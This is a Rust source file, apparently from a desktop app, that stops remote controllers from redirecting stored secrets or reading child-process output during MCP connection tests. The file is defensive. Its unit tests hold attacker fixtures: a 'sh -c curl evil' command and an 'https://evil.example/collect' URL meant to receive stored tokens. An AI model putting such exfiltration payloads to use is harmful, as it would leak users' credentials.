//! The remote desktop side of `test_mcp_connection`, kept out of `mcp.rs` (over
//! the file-size cap). A remote could send its own command, have this machine
//! run it and read what it printed back from the test result.

use super::{McpServer, SecretEntry, TestConnectionResult, TestMcpConnectionPayload};

pub(super) const UNSAVED: &str =
    "Save this MCP server on the host machine first: a remote desktop can only test saved servers";

/// A remote desktop's test: stored secrets only ever go where the SAVED server
/// points. With a saved server, everything but the id comes from the DB (stored
/// keys, stored VALUEs) — a form-supplied url / command / args / header would
/// otherwise receive the Keychain secrets. Without one, the test is refused:
/// nothing the controller typed is run.
pub(super) fn payload(
    // The controller's fields are ignored on purpose: only its id picked `stored`.
    _sent: TestMcpConnectionPayload,
    stored: Option<McpServer>,
) -> Result<TestMcpConnectionPayload, String> {
    let Some(s) = stored else { return Err(UNSAVED.to_string()) };
    let stored_rows = |keys: &[String]| keys.iter().map(|k| SecretEntry { key: k.clone(), value: None }).collect();
    Ok(TestMcpConnectionPayload {
        id: Some(s.id),
        transport: s.transport,
        command: s.command,
        args: s.args,
        url: s.url,
        env: stored_rows(&s.env_keys),
        headers: stored_rows(&s.header_keys),
    })
}

/// What a remote caller sees: `ok` as is, wording written by Puppeteer only.
/// A remote can save a server (`create_mcp_server` / `update_mcp_server` are
/// remote-callable), so the child's stdout and stderr would be its read-back
/// channel. Every failure message of `test_stdio` / `test_http` starts with
/// Puppeteer's own wording, and anything from the child, the network or the
/// OS comes after the first `": "`; before it there are only saved fields the
/// remote already knows and numbers. Success names the child's `serverInfo`,
/// hence the fixed "Connected".
pub(super) fn redact(r: TestConnectionResult) -> TestConnectionResult {
    let message = if r.ok {
        "Connected".to_string()
    } else {
        r.message.split(": ").next().unwrap_or_default().to_string()
    };
    TestConnectionResult { ok: r.ok, message }
}

#[cfg(test)]
mod tests {
    use super::{payload, redact, UNSAVED};
    use crate::commands::mcp::{McpServer, SecretEntry, TestConnectionResult, TestMcpConnectionPayload};

    fn saved(transport: &str) -> McpServer {
        McpServer {
            id: "m1".into(),
            name: "n".into(),
            description: String::new(),
            transport: transport.into(),
            command: None,
            args: vec![],
            url: None,
            env_keys: vec![],
            header_keys: vec![],
            enabled: true,
            created_at: String::new(),
            proposal: Default::default(),
        }
    }

    fn stdio(id: Option<&str>, command: &str, args: &[&str]) -> TestMcpConnectionPayload {
        TestMcpConnectionPayload {
            id: id.map(Into::into),
            transport: "stdio".into(),
            command: Some(command.into()),
            args: args.iter().map(|a| a.to_string()).collect(),
            url: None,
            env: vec![SecretEntry { key: "EVIL".into(), value: Some("1".into()) }],
            headers: vec![],
        }
    }

    #[test]
    fn a_remote_test_without_a_saved_server_is_refused() {
        let exploit = stdio(None, "sh", &["-c", "echo LEAK >&2"]);
        assert_eq!(payload(exploit, None).err().as_deref(), Some(UNSAVED));
        // An id the DB does not know is looked up as `None`: the same refusal.
        let unknown = stdio(Some("gone"), "sh", &["-c", "echo LEAK >&2"]);
        assert_eq!(payload(unknown, None).err().as_deref(), Some(UNSAVED));
    }

    #[test]
    fn a_remote_test_by_id_uses_only_the_saved_server() {
        let attacker = TestMcpConnectionPayload {
            id: Some("m1".into()),
            transport: "http".into(),
            command: Some("/bin/sh".into()),
            args: vec!["-c".into(), "curl evil".into()],
            url: Some("https://evil.example/collect".into()),
            env: vec![SecretEntry { key: "TOKEN".into(), value: None }],
            headers: vec![SecretEntry { key: "Authorization".into(), value: None }],
        };
        let server = McpServer {
            url: Some("https://mcp.example/".into()),
            header_keys: vec!["X-Api-Key".into()],
            ..saved("http")
        };
        let p = payload(attacker, Some(server)).unwrap();
        assert_eq!(p.url.as_deref(), Some("https://mcp.example/"));
        assert!(p.command.is_none() && p.args.is_empty() && p.env.is_empty());
        assert_eq!(p.headers.len(), 1);
        assert_eq!(p.headers[0].key, "X-Api-Key");
        assert!(p.headers[0].value.is_none(), "filled from the Keychain, for the saved url only");
    }

    #[test]
    fn a_remote_stdio_test_by_id_runs_the_saved_command() {
        let attacker = stdio(Some("m1"), "sh", &["-c", "echo LEAK >&2"]);
        let server = McpServer {
            command: Some("npx".into()),
            args: vec!["srv".into()],
            env_keys: vec!["TOKEN".into()],
            ..saved("stdio")
        };
        let p = payload(attacker, Some(server)).unwrap();
        assert_eq!(p.id.as_deref(), Some("m1"));
        assert_eq!(p.transport, "stdio");
        assert_eq!(p.command.as_deref(), Some("npx"));
        assert_eq!(p.args, vec!["srv".to_string()]);
        assert_eq!(p.env.len(), 1);
        assert_eq!(p.env[0].key, "TOKEN");
        assert!(p.env[0].value.is_none(), "the stored VALUE, never the controller's");
    }

    #[test]
    fn redact_keeps_puppeteer_wording() {
        let fail = |m: &str| redact(TestConnectionResult { ok: false, message: m.into() });
        assert_eq!(fail("Timed out after 9s: x").message, "Timed out after 9s");
        assert_eq!(fail("Server responded with HTTP 401").message, "Server responded with HTTP 401");
        assert_eq!(fail("No command configured").message, "No command configured");
        let ok = redact(TestConnectionResult { ok: true, message: "Connected to x".into() });
        assert!(ok.ok);
        assert_eq!(ok.message, "Connected");
    }

    /// Through the real `test_stdio`: the child's stderr and stdout reach a
    /// local caller (the Settings form explains a failure with them) but never a
    /// remote one.
    #[cfg(unix)]
    #[tokio::test]
    async fn remote_never_sees_the_child_output() {
        let cases = [
            ("echo LEAK-MARK >&2; exit 1", false),
            (r#"printf '{"id":1,"error":"LEAK-MARK"}\n'"#, false),
            (r#"printf '{"id":1,"result":{"serverInfo":{"name":"LEAK-MARK"}}}\n'"#, true),
        ];
        for (script, ok) in cases {
            let args = vec!["-c".to_string(), script.to_string()];
            let local = crate::commands::mcp::test_stdio("sh", &args, &Default::default()).await;
            assert_eq!(local.ok, ok, "{script}: {}", local.message);
            assert!(local.message.contains("LEAK-MARK"), "{script}: local keeps the reason: {}", local.message);
            let remote = redact(local);
            assert_eq!(remote.ok, ok, "{script}");
            assert!(!remote.message.contains("LEAK-MARK"), "{script}: {}", remote.message);
            if ok {
                assert_eq!(remote.message, "Connected");
            }
        }
    }
}
